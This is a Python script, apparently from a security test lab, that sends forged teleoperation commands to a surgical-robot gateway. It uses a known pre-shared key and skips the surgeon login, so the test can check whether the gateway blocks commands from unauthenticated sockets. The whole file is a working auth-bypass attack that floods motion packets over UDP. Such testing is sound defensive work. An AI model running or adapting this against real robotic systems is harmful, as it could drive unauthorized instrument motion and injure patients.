"""Valid-PSK teleop from a socket that never performed the R2A1 login.

Threat model: compromised console key, no surgeon credentials. Run from the
attacker container against AUTH_REQUIRED=1. Expected defense: the gateway
does not forward teleop from unauthenticated sockets (H4).
"""
from __future__ import annotations

import argparse
import json
import time

import ravenlink


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="10.213.0.20")
    ap.add_argument("--port", type=int, default=36010)
    ap.add_argument("--psk", default=ravenlink.DEFAULT_PSK)
    ap.add_argument("--rate", type=float, default=100.0)
    ap.add_argument("--duration", type=float, default=30.0)
    ap.add_argument("--seq-start", type=int, default=960000)
    args = ap.parse_args()

    key = ravenlink.psk_key(args.psk)
    n = int(args.rate * args.duration)
    payloads = [
        ravenlink.encode_r2c1(
            ravenlink.make_ustruct(args.seq_start + i, delx=(200, -200), engaged=True),
            args.seq_start + i,
            key,
        )
        for i in range(n)
    ]
    t0 = time.time()
    stats = ravenlink.udp_send(payloads, (args.target, args.port), args.rate)
    print(json.dumps({
        "attack": "authbypass",
        "target": f"{args.target}:{args.port}",
        "seq_range": [args.seq_start, args.seq_start + n - 1],
        "start_wall": t0,
        **stats,
    }), flush=True)


if __name__ == "__main__":
    main()
